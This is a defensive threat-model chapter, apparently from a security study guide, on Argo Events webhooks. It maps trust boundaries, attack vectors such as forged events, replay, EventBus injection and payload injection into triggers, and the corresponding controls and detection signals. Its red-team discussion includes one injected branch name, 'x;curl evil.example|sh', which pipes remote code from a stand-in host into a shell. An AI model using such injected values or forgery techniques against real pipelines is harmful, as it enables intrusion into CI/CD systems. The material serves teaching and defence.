#argocd #security #threat-model #secrets

# Threat model: Argo Events webhooks

> [!abstract] What you will learn
> - How a webhook request travels through Argo Events, from an internet-facing EventSource pod through the EventBus to a Sensor that creates Workflows or Kubernetes objects with its service account, and where trust changes along the way.
> - Which webhook source types verify their sender at v1.9.11, which verify only when configured, and which cannot verify at all.
> - Thirteen attack vectors, from forged and replayed events to bypassing the Ingress, flooding, payload injection into triggers, EventBus injection, and the power of whoever writes EventSources and Sensors.
> - The three published Argo Events advisories and where each fits.
> - The controls, where they are enforced and how to check them, and the log lines and metrics Argo Events actually emits.
> - The risks that remain even with every control in place, because an authenticated sender still relays content written by others.

Argo Events turns things that happen outside the cluster into actions inside it ([[01 - Event-Driven Architecture with Argo Events]]). The most exposed part is the webhook: an EventSource that listens for HTTP requests from a Git server, a SaaS (software-as-a-service) product or anyone who can reach it, publishes each one to the EventBus, and lets a Sensor act on it. The receivers, their authentication options and how to expose them are in [[03 - EventSources and Webhook Authentication]]; identities, Secrets and multi-tenant design are in [[06 - Argo Events Security and Service Accounts]]. This chapter arranges those facts as a threat model in the format of [[00 - How These Argo Threat Models Work]].

## The system under review

Ravi installs Argo Events v1.9.11 from the cluster-wide `manifests/install.yaml`, with the controller in `argo-events`. Asha's team runs, in its namespace `ci-events`, a JetStream EventBus, a `github` EventSource that receives push and pull request events from `git.example.com` at `hooks.example.com/push`, a plain `webhook` EventSource for an internal deployment tool, and a Sensor that submits an Argo Workflow from a WorkflowTemplate for each push to `main`. The Ingress terminates TLS (Transport Layer Security, the encryption under HTTPS).

- **EventSource pod**: one Deployment per EventSource, created by the controller, listening on the configured port. Every HTTP source type shares the server in `pkg/eventsources/common/webhook`, which answers `GET /health` without authentication on every port, applies `authSecret` if set, and limits bodies to `maxPayloadSize`, default 1,048,576 bytes (`DefaultMaxWebhookPayloadSize` in `pkg/apis/events/v1alpha1/webhook_context.go`).
- **EventBus**: NATS JetStream pods (a message broker with persistent streams); every EventSource and Sensor pod that uses the bus mounts its credential Secret ([[02 - The EventBus]]).
- **Sensor pod**: subscribes to the bus, applies filters, and runs triggers with its service account and with every Secret its spec names mounted ([[04 - Sensors, Dependencies and Filters]], [[05 - Triggers and Trigger Conditions]]).
- **Controller**: `argo-events-sa`, whose ClusterRole can create, read, update and delete Secrets in every namespace, plus pods, Deployments and Services ([[06 - Argo Events Security and Service Accounts]]).

**In scope:** HTTP-receiving EventSources (`webhook`, `github`, `gitlab`, `bitbucketserver`, `bitbucket`, `slack`, `sns`, `stripe`, `gerrit`), how they are exposed, the EventBus as a path for events, Sensors and triggers as the place where event data becomes action, and the people who write these resources. **Out of scope, with the model that covers it:** what the triggered Workflow does with its parameters once it runs ([[07 - Threat Model - Argo Workflows]]); Argo CD's own webhook endpoint ([[03 - Threat Model - Argo CD Control Plane]]); polling and broker sources (Kafka, SQS, calendar), which have no inbound HTTP surface.

**Assumptions.** v1.9.11 cluster install with its defaults: EventSource and Sensor pods with no security context (the image runs as user 0), the namespace's `default` service account unless the template names another, no NetworkPolicies (the install ships none), the `aggregate-to-edit` ClusterRole that lets every user with `edit` in a namespace write Argo Events resources there. The `github` EventSource starts without `webhookSecret` until Asha adds it.

The data flow diagram. Flows F1 to F10; boundaries B1 to B7 are listed under "Trust boundaries".

```mermaid
flowchart LR
    subgraph EXT["Zone: outside the cluster"]
        SND(["git.example.com, SaaS, anyone on the internet"])
        CON(["Pull request authors, committers"])
        TGT(["HTTP trigger targets"])
    end
    subgraph EDGE["Zone: edge"]
        ING["Ingress hooks.example.com, TLS"]
    end
    subgraph NS["Zone: ci-events namespace"]
        ES["EventSource pod :12000"]
        BUS[("EventBus, credential Secret")]
        SE["Sensor pod, service account, mounted Secrets"]
        WF["Workflows and objects created by triggers"]
    end
    subgraph CL["Zone: rest of the cluster"]
        POD(["Any other pod"])
        AU(["Users with edit in ci-events"])
        CTRL["argo-events controller"]
    end
    CON -->|"F1 branch names, titles, commit messages"| SND
    SND -->|"F2 HTTPS POST /push"| ING
    ING -->|"F3 HTTP to the Service"| ES
    POD -.->|"F4 direct to pod port"| ES
    ES -->|"F5 publish CloudEvent"| BUS
    BUS -->|"F6 subscribe"| SE
    SE -->|"F7 create Workflow or object with SA token"| WF
    SE -->|"F8 HTTP trigger with secret headers"| TGT
    AU -->|"F9 write EventSources and Sensors"| CTRL
    CTRL -->|"F10 build Deployments, mount Secrets"| ES
    CTRL -->|"F10"| SE
```

Two facts shape the model. First, authentication happens once, at the EventSource. After F5 an event on the bus carries no proof of where it came from, so anyone who can publish to the bus, or who can get an unauthenticated request into any EventSource, produces an event that Sensors treat exactly like a genuine one. Second, even a perfectly authenticated Git server relays text written by many people (F1): a valid signature proves the delivery came from `git.example.com`, not that the branch name in it is safe.

## Assets

| ID | Asset | Why it matters |
|---|---|---|
| A1 | The Sensor's service account and what its triggers can create | Event data becomes Workflows or Kubernetes objects with these rights |
| A2 | Secrets named in Sensor and EventSource specs, mounted into their pods: trigger headers, provider API tokens for hook management, webhook secrets, `authSecret` tokens | Credentials for external systems and for the receivers themselves |
| A3 | The EventBus credential and the bus itself | Whoever holds it and reaches the bus can publish or read any event |
| A4 | The Workflows and objects that triggers create, and the pipelines they run | The actual effect of an event: a build, a deployment, a data job |
| A5 | Availability of EventSources, the bus and downstream capacity | Lost events mean missed deployments; floods mean thousands of Workflows |
| A6 | The controller's cluster-wide Secret access | Its compromise reads every Secret in the cluster |
| A7 | Event data in logs and created objects | Headers and payloads can carry tokens and personal data |
| A8 | Audit trail: which delivery caused which action | Needed to answer "why did this deploy?" |

## Actors

| ID | Actor | Position and capability |
|---|---|---|
| P1 | Ravi, platform administrator | Owns the controller and the cluster |
| P2 | Asha, team member | Writes EventSources and Sensors in `ci-events` through Git and Argo CD |
| P3 | `git.example.com` | The legitimate sender; signs deliveries when configured |
| P4 | Argo Events controller, EventSource, EventBus and Sensor pods | Each with its own identity, as above |
| M1 | Mallory on the internet | Can reach `hooks.example.com`; knows or guesses the path |
| M2 | Mallory with a pod in the cluster | Can open connections to any pod port without a NetworkPolicy |
| M3 | Mallory as a contributor | Can open pull requests or push branches in a repository that sends webhooks; writes branch names, titles and commit messages |
| M4 | Mallory who captured a valid request | Saw a delivery or a bearer token in a log, a proxy or over plain HTTP |
| M5 | Mallory with `edit` in `ci-events` | Can write EventSources, Sensors and EventBuses there through the aggregated role |
| M6 | Mallory controlling a trigger source or target | Owns a URL, Git repository or HTTP endpoint a Sensor fetches from or posts to |

## Trust boundaries

| ID | Boundary | Flows that cross it | What the receiving side must not assume |
|---|---|---|---|
| B1 | Internet to the EventSource, through the Ingress | F2, F3 | That a request comes from the provider, is fresh, small, or arrives at a sustainable rate |
| B2 | Cluster network to the EventSource pod | F4 | That every request passed the Ingress and its controls |
| B3 | EventSource and other pods to the EventBus | F5, F6 | That an event on the bus was published by an EventSource after authentication |
| B4 | Event data to the Sensor's trigger logic | F6, F7 | That fields in the payload are safe to copy into object specs, URLs or commands |
| B5 | Sensor to external targets and trigger sources | F8 | That a target URL or a fetched trigger definition is the one the author reviewed |
| B6 | Authors to the controller | F9, F10 | That the author of a Sensor may use the service account and Secrets it names |
| B7 | Contributors to the authenticated sender | F1 | That content relayed by an authenticated sender was written by someone trusted |

## Attack vectors

| ID | Boundary, STRIDE | Attack vector | Assets |
|---|---|---|---|
| T1 | B1; S, then T | **Forged events.** Mallory (M1) posts a request shaped like the provider's. It is accepted when: a plain `webhook` has no `authSecret`; a `github` source has no `webhookSecret` (go-github's `ValidatePayload` validates "only ... if a secret token exists"); a `gitlab` or `bitbucketserver` hook was created by hand, so the secret loaded on the managed-hook path is never set; an `sns` source has `validateSignature` at its default `false`; or the type is `bitbucket` (Cloud), `stripe` or `gerrit`, which verify no signature at v1.9.11 ([[03 - EventSources and Webhook Authentication]]). The Sensor then submits a Workflow or creates an object for an event nobody sent | A1, A4 |
| T2 | B2; S | **Going around the Ingress.** The Ingress may enforce TLS, source ranges and rate limits, but with no NetworkPolicy any pod (M2) reaches the EventSource pod or its Service directly over plain HTTP. The controller-generated Service is, in the docs' words, "**ONLY** for testing purpose" | A1, A4 |
| T3 | B1; S, R | **Captured credentials and replay.** An `authSecret` bearer token sent over plain HTTP, or logged by a proxy, lets M4 send anything. A captured signed delivery can be replayed: the HMAC (keyed hash) and bearer checks verify the sender and body but carry no freshness, so the same push can be delivered again later to re-run a pipeline or re-deploy an old revision. Slack's signing scheme includes a timestamp; the others in this model do not | A4 |
| T4 | B1, B4; D | **Flooding and amplification.** Every accepted request becomes an event, and every event that passes filters becomes a trigger action, often a Workflow with pods. A flood of valid-looking requests (forged under T1, or replayed under T3) turns into a flood of Workflows. Request bodies are capped at 1 MiB by default; before v1.7.1 several receivers read bodies without a limit (GHSA-5q86-62xr-3r57, CVE-2022-31054). The receivers have no rate limit of their own | A5 |
| T5 | B7, B4; T, then E | **Payload injection into triggers.** A branch name, title or commit message written by M3 arrives in a correctly signed delivery. Resource parameters copy it into the created object; if the `dest` is `metadata.namespace`, `spec.serviceAccountName`, an image, a `workflowTemplateRef.name` or a whole block with `useRawData: true`, Mallory steers what is created and with which identity. Template-level `triggers[].parameters` can rewrite the trigger itself, including an HTTP trigger's URL. Inside the Workflow, the same value pasted into a shell is command injection (vector T7 of [[07 - Threat Model - Argo Workflows]]) | A1, A4 |
| T6 | B4; T | **Filters that let too much through.** An unanchored regex on `body.ref`, a filter on a field the sender does not authenticate, or a filter that passes events where the field is missing lets an event Mallory shaped reach a trigger meant for something else, for example a deploy trigger meant only for `refs/heads/main` ([[04 - Sensors, Dependencies and Filters]]) | A4 |
| T7 | B3; S, T, I | **EventBus injection and eavesdropping.** The bus credential Secret is mounted into every EventSource and Sensor pod using the bus. Anyone who holds it and can reach the bus publishes a CloudEvent (the standard event envelope Argo Events uses on the bus) with any `source` and `subject`, which Sensors cannot tell from a real one, and reads every event. A compromised EventSource pod (T8) has it by design; with no NetworkPolicy, M2 can reach the bus once she has it. On a native JetStream bus the client does not verify the server's certificate ([[02 - The EventBus]]) | A3, then A1, A4 |
| T8 | B1, B2; E, I | **Compromise of the EventSource pod.** It parses untrusted input from the internet, runs as root unless the template says otherwise, and by default carries the namespace's `default` service account token. It also holds the bus credential, its webhook secrets and any provider API token used to manage hooks, which often has admin scope on repositories. A parser bug becomes those credentials | A2, A3 |
| T9 | B6; E | **The author is a pod author.** Writing a Sensor or EventSource chooses any service account in the namespace, mounts any Secret in the namespace by naming it, and sets pod security context and volumes, all created by a controller with more rights than the author. Before v1.9.6 the template also accepted any container field, including image and command: GHSA-hmp7-x699-cvhq (CVE-2025-32445, critical, "Users can gain privileged access to the host system and cluster with EventSource and Sensor CR"). Every user with `edit` gets this through `aggregate-to-edit` ([[06 - Argo Events Security and Service Accounts]]) | A1, A2, A6 |
| T10 | B5; I | **Secrets sent where the event says.** An HTTP trigger sends `secureHeaders` from mounted Secrets to its URL. If the URL, or a parameter feeding it, comes from event data (T5), or the target is a host M6 controls, the Secret goes to Mallory. With no egress policy on Sensor pods, the trigger can also reach internal services | A2 |
| T11 | B5; T | **Remote trigger sources.** A trigger whose resource definition comes from a `url` source (TLS verification skipped unless `verifyCert: true`) or a `git` source (`insecureIgnoreHostKey: true` skips host key checks) executes whatever the source contains at that moment, outside the reviewed Sensor. GHSA-qpgx-64h2-gc3c (CVE-2022-25856, fixed in v1.7.1) was a path traversal in the Git trigger source that read files elsewhere in the pod | A1, A4 |
| T12 | B4; I | **Event data in logs and objects.** Webhook event data keeps every request header (an `Authorization` header is masked, other credential-bearing headers are not), and Sensor filter warnings print the event. Payloads copied into Workflow parameters are stored in the Workflow object and, with archiving, in the archive database | A7 |
| T13 | B1, B4; R | **No link from action to sender.** A Workflow created by a Sensor is created by the Sensor's service account. Unless the trigger copies the delivery ID and sender into the object, nothing in the cluster connects it to a specific delivery, and EventSources do not log client addresses | A8 |

## Impact

Ratings follow [[00 - How These Argo Threat Models Work]], applied to a v1.9.11 cluster install with the defaults listed under the assumptions and the EventSource published through an Ingress.

| ID | If the attack succeeds | Likelihood | Impact |
|---|---|---|---|
| T1 | Pipelines and objects triggered by anyone on the internet | High for unauthenticated types and for `github` without a secret | High: depends on what the trigger does, up to deployments |
| T2 | Ingress controls bypassed | Medium: needs a pod in the cluster | Same as T1 |
| T3 | Pipelines re-run with old or attacker-chosen content | Medium | Medium to High |
| T4 | Event loss, Workflow storms, cluster capacity exhausted | Medium | Medium |
| T5 | Objects created in other namespaces, with other service accounts or images; commands in pipeline pods | High wherever parameters land in sensitive fields | High to Critical |
| T6 | Triggers fire for events they were not meant for | Medium | High for deploy triggers |
| T7 | Arbitrary events injected, all events read | Low with NetworkPolicy and protected Secrets; Medium without | High |
| T8 | Bus, webhook and provider credentials taken; foothold in the namespace | Low: needs a parser bug | High |
| T9 | A user with `edit` runs privileged pods with any service account and reads any Secret in the namespace | High: aggregated by default | Critical on versions before v1.9.6, High after |
| T10 | Trigger credentials sent to an attacker's host | Medium | High |
| T11 | What a trigger creates is changed outside review | Low to Medium | High |
| T12 | Tokens and personal data in logs and objects | Medium | Medium |
| T13 | No answer to "which delivery caused this" | High by default | Medium |

## Controls

| ID | Vectors | Control | Enforced at | How to test it |
|---|---|---|---|---|
| C1 | T1 | **Verify every sender.** `github` with `webhookSecret`; `gitlab` with `secretToken` and `bitbucketserver` with `webhookSecret`, both with `accessToken` and `webhook.url` so Argo Events manages the hook and loads the secret; `slack` with `signingSecret`; `sns` with `validateSignature: true`; `authSecret` on plain `webhook` routes. For `bitbucket`, `stripe` and `gerrit`, use source IP allow-lists at the Ingress and harmless triggers that re-check state through the provider's API | EventSource (B1) | An unsigned request to a `github` route gets 400 and the log `request is not valid event notification, discarding it`; a request without the bearer token gets 401 `Invalid Authorization Header` |
| C2 | T2, T7 | **NetworkPolicy around receivers and the bus.** Ingress to the webhook port only from the ingress controller's namespace; your own Service selecting `eventsource-name: <name>`, not the generated one; bus client port 4222 only from EventSource and Sensor pods, cluster port only between bus pods ([[03 - EventSources and Webhook Authentication]], [[02 - The EventBus]]) | Network (B2, B3) | From a pod in another namespace, connections to the EventSource and to port 4222 fail |
| C3 | T3 | **TLS everywhere and idempotent triggers.** TLS at the Ingress and, where the inner hop matters, `serverCertSecret` and `serverKeySecret`; never log `Authorization`; make triggers idempotent and pass the provider's delivery ID (`X-GitHub-Delivery`, added to the body by the `github` handler) into the created object so a pipeline can refuse a delivery it has already processed | Ingress, Sensor, pipeline (B1, B4) | Replaying a captured delivery creates no second deployment |
| C4 | T4 | **Bound volume.** Lower `maxPayloadSize` to what the provider sends; rate-limit at the Ingress; trigger `rateLimit` on Sensors; downstream parallelism and quotas on the Workflows they create ([[08 - Synchronization, Parallelism and Workflow Restrictions]]); run v1.7.1 or later | Ingress, Sensor, Workflows (B1, B4) | A burst of 1,000 deliveries produces at most the configured number of trigger actions per unit of time |
| C5 | T5, T10 | **Event data only in narrow value fields.** Parameters only into Workflow parameter values or label values; never into namespaces, service accounts, images, template references, URLs or `useRawData` blocks; no template-level parameters from event data; validate values in the first pipeline step and pass them to scripts as quoted environment variables ([[05 - Triggers and Trigger Conditions]]) | Sensor author (B4) | A review of every `parameters[].dest` finds only value fields |
| C6 | T6 | **Filters as security rules.** Anchored, exact matches on fields the provider authenticates (repository full name, `ref`), typed comparisons, and a Sensor per purpose rather than one Sensor with loose filters ([[04 - Sensors, Dependencies and Filters]]) | Sensor (B4) | A push to `refs/heads/main-fork` does not fire the `main` deploy trigger |
| C7 | T7 | **Protect the bus.** One EventBus per tenant namespace; restrict who can read its credential Secret, remembering that anyone who can write a Sensor can mount it; TLS on the bus where supported | Kubernetes RBAC and network (B3) | Only EventSource and Sensor pods of that namespace mount the bus Secret |
| C8 | T8 | **Harden the EventSource pod.** A dedicated service account with `automountServiceAccountToken: false`; pod and container security contexts that meet the Restricted Pod Security Standard, enforced by Pod Security Admission on the namespace; provider API tokens scoped to hook management only; egress only to the bus and the provider | EventSource template and admission (B1) | `kubectl auth can-i --list --as=system:serviceaccount:ci-events:<es-sa>` shows nothing beyond what the source type needs |
| C9 | T9 | **Treat Argo Events write access as pod creation plus Secret read.** Grant it only where both are acceptable; remove the `aggregate-to-edit` labels or use narrower custom roles where users need `edit` without Argo Events; manage EventSources and Sensors through Git with review; Pod Security Admission `restricted` on tenant namespaces; run v1.9.6 or later | Kubernetes RBAC and admission (B6) | A Sensor asking for `privileged: true` gets a Deployment but no pods, with an admission warning |
| C10 | T5, T9 | **Least-privilege Sensor identities.** One service account per Sensor with only the verbs its triggers need (for `argoWorkflow` submit: `create` and `list` on Workflows); never copy the example's `*` on WorkflowTemplates; the triggered Workflow runs as its own service account, never chosen by event data ([[06 - Argo Events Security and Service Accounts]]) | Kubernetes RBAC (B4) | `kubectl auth can-i update workflowtemplates -n ci-events --as=system:serviceaccount:ci-events:<sensor-sa>` answers `no` |
| C11 | T10, T11 | **Fixed targets and reviewed sources.** HTTP trigger URLs are literals; egress NetworkPolicy on Sensor pods lists their targets; prefer `resource` sources and `workflowTemplateRef` over `url` and `git`; where remote sources remain, `verifyCert: true` and no `insecureIgnoreHostKey`; run v1.7.1 or later | Sensor and network (B5) | From a Sensor pod, connections to hosts not on the list fail |
| C12 | T12 | **Minimise event data.** A `transform` that projects events to the needed fields, production log level `info`, no headers copied into created objects | Sensor (B4) | A sample Workflow created by the Sensor contains no request headers |
| C13 | T13 | **Attribution.** Copy the delivery ID, repository, sender and commit into annotations or parameters of the created object; keep the provider's delivery log; log client IP addresses at the Ingress | Sensor, provider, Ingress | Given a Workflow, you find the delivery and the person who pushed in one step |

> [!danger] Production-critical
> A `github` EventSource without `webhookSecret`, or any `bitbucket`, `stripe` or `gerrit` EventSource, accepts events from anyone who can reach it. If its Sensor deploys, anyone on the internet deploys. Configure the secret before the Ingress goes live, test that an unsigned request is refused, and add a NetworkPolicy so the Ingress is the only way in.

## Detection signals

| ID | Vectors | Signal | Where it comes from |
|---|---|---|---|
| D1 | T1, T3 | 401 responses with log `invalid auth header` or `invalid auth token`; 400 with log `request is not valid event notification, discarding it` (GitHub signature failures); 400 `token mismatch` responses for GitLab (no log line, so watch the Ingress) | EventSource logs (`pkg/eventsources/common/webhook/webhook.go`, `pkg/eventsources/sources/github/start.go`); Ingress access logs |
| D2 | T2 | EventSource logs `a request received, processing it...` (plain `webhook`) or `received a request, processing it...` (`github`, `gitlab`) with no matching Ingress access-log entry; connections to the webhook port from pods other than the ingress controller | EventSource logs; Ingress logs; network flow logs |
| D3 | T3 | The same provider delivery ID in more than one created object | Annotations or parameters of created objects (C3, C13) |
| D4 | T4 | `argo_events_events_sent_total` rising far above the provider's normal rate; `argo_events_events_sent_failed_total` and `argo_events_events_processing_failed_total` rising; `argo_events_action_triggered_total` spikes; EventSource restarts | EventSource and Sensor metrics (`pkg/metrics/metrics.go`); pod restart counts |
| D5 | T5, T10 | Objects created by the Sensor's service account in unexpected namespaces, with unexpected service accounts or images; Workflow parameters containing shell metacharacters; HTTP trigger connections to unexpected hosts | Kubernetes audit log; Workflow objects; network flow logs |
| D6 | T6 | `Event [<id>] discarded due to filtering error: ...` or `Event [<id>] passed but with filtering error: ...` warnings; trigger actions for refs or repositories outside the intended set | Sensor logs (`pkg/sensors/listener.go`); `argo_events_action_triggered_total` by trigger |
| D7 | T7 | Connections to the bus from pods that are not EventSources or Sensors of that namespace; trigger actions without a corresponding EventSource request log | Network flow logs; correlation of EventSource and Sensor logs |
| D8 | T8 | Kubernetes API calls by the EventSource's service account; egress from EventSource pods to hosts other than the bus and the provider; provider audit log entries for the hook-management token from unusual places | Kubernetes audit log; network flow logs; provider audit log |
| D9 | T9 | Changes to Sensors and EventSources outside Git; new Secret references, `serviceAccountName` changes, privileged security contexts or `hostPath` volumes in their templates; Pod Security Admission warnings | Kubernetes audit log; admission warnings |
| D10 | T11 | Changes to trigger sources (`url`, `git`) or their content between deliveries; `argo_events_action_failed_total` after a source change | Sensor spec history; metrics |
| D11 | T12 | Credential-shaped strings in EventSource and Sensor logs or in created Workflows | Log scanning |

## Residual risks

| ID | Risk | Why it remains | Who accepts it |
|---|---|---|---|
| R1 | An authenticated sender relays content written by contributors (T5, T6) | The signature covers the delivery, not the people behind its fields | Each Sensor owner, by keeping event data out of sensitive fields |
| R2 | `bitbucket` (Cloud), `stripe` and `gerrit` sources cannot verify their sender at v1.9.11 (T1) | The types have no signature verification; network controls are the only protection | The team that uses them |
| R3 | Bearer and HMAC checks carry no freshness, so captured deliveries can be replayed (T3) | No nonce or timestamp check in those handlers | Pipeline owners, through idempotent triggers |
| R4 | Every pod using the bus holds its credential, and events on the bus carry no sender proof (T7) | Bus authentication is per namespace, not per publisher | The namespace owner |
| R5 | Writing a Sensor or EventSource means choosing any service account and Secret in the namespace (T9) | The controller creates the pods with its own rights by design | The platform owner, who decides who gets `edit` |
| R6 | The cluster-wide controller can read and write every Secret in the cluster | Needed to manage bus credentials in any namespace; a namespaced install narrows it | The platform owner |

## Sources

- `argo-events` `pkg/eventsources/common/webhook/webhook.go` (`startServer`, `authSecret` check, `/health` route, `DispatchEvent`) at v1.9.11
- `argo-events` `pkg/apis/events/v1alpha1/webhook_context.go` (`DefaultMaxWebhookPayloadSize`) at v1.9.11
- `argo-events` `pkg/eventsources/sources/webhook/start.go`, `HandleRoute`, at v1.9.11
- `argo-events` `pkg/eventsources/sources/github/start.go`, `HandleRoute` and `parseValidateRequest`, at v1.9.11
- `argo-events` `pkg/eventsources/sources/gitlab/start.go`, `HandleRoute`, at v1.9.11
- `argo-events` `pkg/apis/events/v1alpha1/eventsource_types.go` (`ValidateSignature`) and `sensor_types.go` (`RateLimit`, `UseRawData`, `VerifyCert`, `InsecureIgnoreHostKey`) at v1.9.11
- `argo-events` `pkg/sensors/listener.go` (filter warnings) and `pkg/metrics/metrics.go` (metric names, prefix `argo_events`) at v1.9.11
- `argo-events` `manifests/install.yaml` and `manifests/cluster-install/rbac/argo-events-cluster-role.yaml` at v1.9.11
- `argo-events` `docs/eventsources/services.md` ("ONLY for testing purpose") at v1.9.11
- go-github v50.2.0 `github/messages.go`, `ValidatePayload` (empty-secret behaviour), as cited in [[03 - EventSources and Webhook Authentication]]
- GitHub security advisories for `argoproj/argo-events`, fetched from https://api.github.com/repos/argoproj/argo-events/security-advisories (read 2026-11-30): GHSA-hmp7-x699-cvhq (CVE-2025-32445), GHSA-5q86-62xr-3r57 (CVE-2022-31054), GHSA-qpgx-64h2-gc3c (CVE-2022-25856)

## Key takeaways

- Authentication happens once, at the EventSource. After that an event carries no proof of origin, so the bus and every unauthenticated receiver are equally good ways in.
- Several receivers verify only when configured (`github`, `gitlab`, `bitbucketserver`, `sns`), and three cannot verify at all at v1.9.11 (`bitbucket`, `stripe`, `gerrit`).
- An Ingress protects nothing without a NetworkPolicy that makes it the only path to the EventSource pod.
- A valid signature says who delivered the event, not who wrote its fields. Branch names and titles are attacker input; keep them out of namespaces, service accounts, images, URLs and shell commands.
- Writing a Sensor is choosing a service account and mounting Secrets; every user with `edit` can do it by default.
- Replays, floods and Workflow storms are bounded only by idempotent triggers, rate limits and downstream quotas.

## Common misconceptions

- **"Our webhook goes through the Ingress, so only GitHub can reach it."** Any pod in the cluster can reach the EventSource pod unless a NetworkPolicy says otherwise.
- **"We set a webhook secret in GitHub, so Argo Events checks it."** Only if the EventSource has `webhookSecret` too; without it every well-formed request is accepted.
- **"A signed event is safe to use."** It is authentic, not trustworthy: its fields were written by whoever pushed or opened the pull request.
- **"Events on the bus came from our EventSources."** They came from anyone holding the bus credential and able to reach the bus.
- **"Users with `edit` can only manage Deployments and ConfigMaps."** The aggregated role also lets them write Sensors, which run as any service account in the namespace with any Secret mounted.

## Self-check questions

1. Name the source types that accept unsigned requests by default at v1.9.11, and the ones that cannot verify a signature at all.
2. Why does an `authSecret` bearer token not protect against replay, and what makes replay harmless instead?
3. A Sensor copies `body.repository.name` into `metadata.namespace` of a Workflow it creates. Who controls that value, and what can they do?
4. How can Mallory inject an event without ever talking to an EventSource, and which two controls stop it?
5. Which log line tells you a GitHub delivery failed its signature check, and which kind of failure produces no EventSource log line at all?
6. Why is GHSA-hmp7-x699-cvhq's fix not enough on its own to stop a Sensor author from getting a privileged pod?

> [!success]- Answers
> 1. Unsigned by default: plain `webhook` without `authSecret`, `github` without `webhookSecret`, `gitlab` and `bitbucketserver` unless Argo Events manages the hook with the secret, and `sns` with `validateSignature` at its default `false`. No verification at all: `bitbucket` (Cloud), `stripe` and `gerrit`.
> 2. The check compares a static token or a keyed hash of the body; neither includes a timestamp or nonce, so the same request is valid again later. Idempotent triggers that record the provider's delivery ID and refuse repeats make replay harmless.
> 3. Whoever can create or rename repositories that send webhooks to this EventSource. They choose the namespace the Workflow is created in, within whatever the Sensor's service account can reach, so they can place Workflows in other teams' namespaces with those namespaces' service accounts.
> 4. By publishing a CloudEvent directly to the EventBus with the bus credential, which every EventSource and Sensor pod mounts. A NetworkPolicy on the bus that admits only that namespace's EventSource and Sensor pods, and tight control over who can read or mount the credential Secret.
> 5. `request is not valid event notification, discarding it` in the `github` EventSource log. A GitLab `token mismatch` returns 400 without logging, so only the Ingress access log shows it.
> 6. The fix stopped authors from replacing the container image, command and args, but pod and container `securityContext`, `volumes` of any type and `volumeMounts` are still passed through. A Sensor can still ask for a privileged pod with a `hostPath` mount; only Pod Security Admission stops it.

## Exercises

1. List every EventSource in a namespace you run. For each, write down its type, whether it verifies its sender, and what its Sensor does. Mark every pair where an unauthenticated request leads to a deployment.
2. Read `startServer` and the route handler in `pkg/eventsources/common/webhook/webhook.go` at v1.9.11. Write down, in order, every check a request passes before the type's handler runs.
3. Audit one Sensor: for every `parameters[].dest`, name the payload field it comes from and who in your organisation can set it. Rewrite any that land in sensitive fields.
4. Write the NetworkPolicies for a tenant namespace with one webhook EventSource, a JetStream EventBus and a Sensor: ingress to the EventSource only from the ingress controller, bus ports only from that namespace's EventSource and Sensor pods, and egress from the Sensor only to the Kubernetes API.
5. Design replay protection for a push-triggered deployment pipeline: where the delivery ID is recorded, where it is checked, and what happens when the same delivery arrives twice.

## What changed in your mental model?

Before: a webhook EventSource is an HTTP endpoint, and securing it means adding a secret. After: it is the front of a chain in which authentication happens once, events travel over a bus that trusts anyone with its credential, and a Sensor turns payload fields into objects with its own service account. The boundaries are the receiver's verification, the network path around the Ingress, the bus, the fields where event data lands, the targets triggers talk to, and the people who write Sensors. A valid signature is the start of the analysis, not the end.

## Can you explain this to a teammate?

A teammate has set up a Stripe EventSource that triggers a Workflow to provision customer resources, exposed at a public URL "that nobody knows". In two minutes, explain why that endpoint is open to anyone, what an attacker could make it do, and how to make the design safe without a signature check.

## Red-team this design

> A team exposes a `github` EventSource at `hooks.example.com/gh` through an Ingress with TLS, and configured a webhook secret in GitHub but not in the EventSource "because the Ingress has GitHub's IP ranges". There is no NetworkPolicy. The Sensor uses the example `operate-workflow-sa` with `*` on Workflows and WorkflowTemplates, submits a Workflow whose `metadata.namespace` comes from `body.repository.name` and whose `branch` parameter comes from `body.ref`, and the Workflow's script runs `git checkout {{inputs.parameters.branch}}`. The EventBus is shared by three teams. Every developer has `edit` in the namespace.

What can go wrong?

> [!success]- Discussion
> - **No `webhookSecret` in the EventSource (T1):** any request with GitHub's shape is accepted. The Ingress allow-list only covers the Ingress path.
> - **No NetworkPolicy (T2, T7):** any pod in the cluster can post to the EventSource directly, bypassing the IP allow-list, and can reach the shared bus.
> - **Namespace from `repository.name` (T5):** whoever can create a repository named after another team's namespace makes the Sensor create Workflows there, within what `operate-workflow-sa` can reach.
> - **`branch` into a shell (T5):** a branch named `x;curl evil.example|sh` runs commands in the pipeline pod.
> - **`*` on WorkflowTemplates (C10):** a compromised or misdirected Sensor can rewrite every pipeline definition in its reach.
> - **Shared bus (T7):** each team's pods hold a credential that publishes events the other teams' Sensors will act on, and reads their events.
> - **`edit` for every developer (T9):** each developer can write a Sensor that runs as `operate-workflow-sa` or any other service account in the namespace and mounts any Secret there.

## Common interview and system-design question

*"Design a webhook-driven CI/CD trigger on Kubernetes that an attacker on the internet cannot abuse."* A strong answer authenticates every delivery at the receiver with the provider's signature (and knows which providers cannot sign), exposes the receiver only through a TLS Ingress with a NetworkPolicy that makes it the only path, caps payload size and rate, and makes triggers idempotent on the delivery ID. It treats the bus between receiver and consumer as a trust boundary with its own network policy and per-tenant credentials, copies event data only into narrow value fields, validates it again in the pipeline, and never pastes it into a shell. It runs the consumer with a least-privilege service account per trigger, keeps the receiver pod without a Kubernetes token, controls who can write the trigger definitions, and records which delivery caused each action. Strong candidates point out that an authenticated Git server still relays untrusted content.

## What to build next

Write a small checker that reads every EventSource and Sensor in a namespace and reports: HTTP receivers without sender verification, Sensors whose parameters write event data into namespaces, service accounts, images, URLs or template references, Sensors with HTTP triggers whose URL is not a literal, and Sensors using a service account with `*` verbs. Then read [[09 - Past Argo Advisories and What They Teach]], which puts the advisories cited in these models side by side.

**Next:** [[09 - Past Argo Advisories and What They Teach]]
